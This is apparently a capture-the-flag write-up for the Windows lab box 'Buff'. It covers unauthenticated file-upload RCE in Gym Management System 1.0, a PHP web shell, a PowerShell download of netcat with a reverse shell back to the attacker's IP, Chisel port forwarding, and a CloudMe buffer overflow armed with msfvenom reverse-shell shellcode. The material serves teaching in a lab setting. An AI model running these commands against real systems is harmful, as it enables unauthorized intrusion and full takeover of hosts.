# Buff

## Summary

| | |
|---|---|
| **OS** | Windows |
| **Difficulty** | Easy |
| **IP** | 10.129.2.18 |
| **Date** | 2027-01-01 |

Buff is a Windows box that exposes a single web application on port `8080`. The site is built on **Gym Management System 1.0**, which has a well-known **unauthenticated file-upload flaw** that gives remote code execution. From a web shell we pull over `netcat`, get an interactive shell as `buff\shaun`, and grab the user flag. For privilege escalation we find **CloudMe 1.11.2** running only on `127.0.0.1:8888`. We forward that local port back to our machine with **Chisel**, then fire a **buffer overflow** against it using a public PoC re-armed with our own `msfvenom` shellcode, landing a shell as `buff\administrator`.

> **Attack path:** Gym Management System 1.0 unauthenticated upload RCE (EDB-48506) → web shell → stage `nc64.exe`, reverse shell as `buff\shaun` → local-only CloudMe 1.11.2 on `127.0.0.1:8888` → Chisel reverse port-forward → CloudMe buffer overflow (EDB-48389) with custom shellcode → reverse shell as `buff\administrator` → root

## Enumeration

```bash
nmap -sS --open -Pn -p- -T5 10.129.2.18
```

![full TCP port scan](images/nmap-allports.jpg)

Only a single port is open, which is unusual for a Windows box — no SMB, no RDP, no WinRM.

```bash
nmap -sVC -p 8080 10.129.2.18
```

![service scan on 8080](images/nmap-service.jpg)

| Port | Service | Version |
|------|---------|---------|
| 8080 | HTTP | Apache 2.4.43 (Win64) OpenSSL/1.1.1g PHP/7.4.6 |

The page title is *mrb3n's Bro Hut* — a fitness website served by Apache/PHP on Windows. With everything behind one web app, the only way in is through the site itself.

![web home page](images/web-home.jpg)

Browsing the navigation, the **Contact** page leaks the exact software and version powering the site:

> *Made using Gym Management Software 1.0*

![contact page shows Gym Management Software 1.0](images/web-contact.jpg)

Probing further, the application exposes an `/upload.php` endpoint. Hitting it directly throws a PHP notice that both confirms the endpoint is live and discloses the full web root path on disk:

> `Notice: Undefined index: id in C:\xampp\htdocs\gym\upload.php on line 4`

![upload.php PHP notice](images/upload-error.jpg)

## Exploitation / Foothold

"Gym Management System 1.0" has a public **unauthenticated remote code execution** exploit ([Exploit-DB 48506](https://www.exploit-db.com/exploits/48506)) that abuses the unrestricted file upload in `upload.php`. Here I used the Node.js port of the exploit, which drops a PHP web shell (`web.php`) and shows how to call it:

![exploit usage](images/exploit-usage.jpg)

```bash
node exploit.js -i 10.129.2.18 -p 8080
```

![running the exploit to upload a web shell](images/exploit-run.jpg)

The upload succeeds and we get a command web shell at `http://10.129.2.18:8080/web.php?cmd=<command>`. A web shell is clumsy to work in, so we upgrade to a real reverse shell. First, serve `netcat` from our machine:

```bash
python3 -m http.server 7000
```

![hosting nc over HTTP](images/nc-transfer.jpg)

Then, through the web shell, download `nc64.exe` onto the target and execute it against our listener:

```text
# download netcat to the target
http://10.129.2.18:8080/web.php?cmd=powershell -c "Invoke-WebRequest -Uri http://10.10.15.251:7000/nc64.exe -Outfile C:/users/public/nc.exe"

# fire the reverse shell
http://10.129.2.18:8080/web.php?cmd=C:\users\public\nc.exe 10.10.15.251 7676 -e cmd.exe
```

With a listener waiting (`nc -lvp 7676`), we catch an interactive shell as `buff\shaun`:

![reverse shell as buff\shaun](images/reverse-shell.jpg)

The user flag is on Shaun's desktop:

```text
C:\Users\shaun\Desktop> type user.txt
```

![user flag](images/user-flag.jpg)

## Privilege Escalation

Enumerating Shaun's profile turns up an interesting binary in his `Downloads` folder: **`CloudMe_1112.exe`** — the installer for CloudMe 1.11.2. Checking which services listen locally confirms something is bound to the loopback interface:

```cmd
netstat -ano | findstr TCP | findstr 127
```

![netstat shows 127.0.0.1:8888 listening](images/netstat.jpg)

CloudMe is running on `127.0.0.1:8888`, reachable only from the host itself. CloudMe 1.11.2 has a public **buffer overflow**:

```bash
searchsploit cloudme
```

![searchsploit results for cloudme](images/searchsploit-cloudme.jpg)

The target PoC is [Exploit-DB 48389](https://www.exploit-db.com/exploits/48389) (CloudMe 1.11.2 — Buffer Overflow). Because the service only listens on loopback, we can't reach `8888` directly — we tunnel it out with **Chisel**. We stage `chisel.exe` on the target the same way we staged `nc64.exe`, then start a reverse server on our side:

```bash
chisel server -p 3333 --reverse
```

![chisel server](images/chisel-server.jpg)

And connect back from the target, forwarding its local `8888` to our `8888`:

```cmd
chisel.exe client 10.10.15.251:3333 R:8888:127.0.0.1:8888
```

![chisel client connected](images/chisel-client.jpg)

CloudMe's port is now reachable locally on our machine. The PoC ships with a `calc.exe` proof-of-concept payload and, importantly, documents the bad characters (`\x00\x0A\x0D`):

![original PoC with bad characters noted](images/poc-original.jpg)

We generate our own reverse-shell shellcode with the same bad characters excluded:

```bash
msfvenom -a x86 -p windows/shell_reverse_tcp LHOST=10.10.15.251 LPORT=4455 \
  -b '\x00\x0A\x0D' -f python -v payload
```

![generating shellcode with msfvenom](images/msfvenom.jpg)

…and swap the PoC's payload for the one we just built:

![PoC re-armed with our shellcode](images/poc-modified.jpg)

With a listener ready (`nc -lvp 4455`), we run the exploit against the forwarded port:

```bash
python3 48389.py
```

![running the CloudMe exploit](images/run-cloudme-exploit.jpg)

CloudMe runs in the context of the administrator, so the overflow hands us a shell as `buff\administrator` and the root flag:

```text
C:\Windows\system32> whoami
buff\administrator
C:\Windows\system32> type C:\Users\Administrator\Desktop\root.txt
```

![root flag as buff\administrator](images/root-flag.jpg)

## Flags

| Flag | Location |
|------|----------|
| User | `C:\Users\shaun\Desktop\user.txt` |
| Root | `C:\Users\Administrator\Desktop\root.txt` |

> Flag values are not published.

## Conclusion and lessons learned

- **Version disclosure is a foothold.** A single line on the contact page ("Gym Management Software 1.0") was enough to map the app to a public unauthenticated RCE — reading every page of a web app pays off.
- **Loopback services are fair game.** The real privilege-escalation vector, CloudMe, was invisible from the network; it only showed up in `netstat` from inside the box. Always enumerate locally-bound ports after getting a shell.
- **Pivoting with Chisel.** Port forwarding turned an unreachable loopback service into a local target, making a classic buffer overflow exploitable end to end.
- **Re-arming a PoC.** Respecting the documented bad characters and regenerating shellcode with `msfvenom` is the difference between a working exploit and a crashed service.
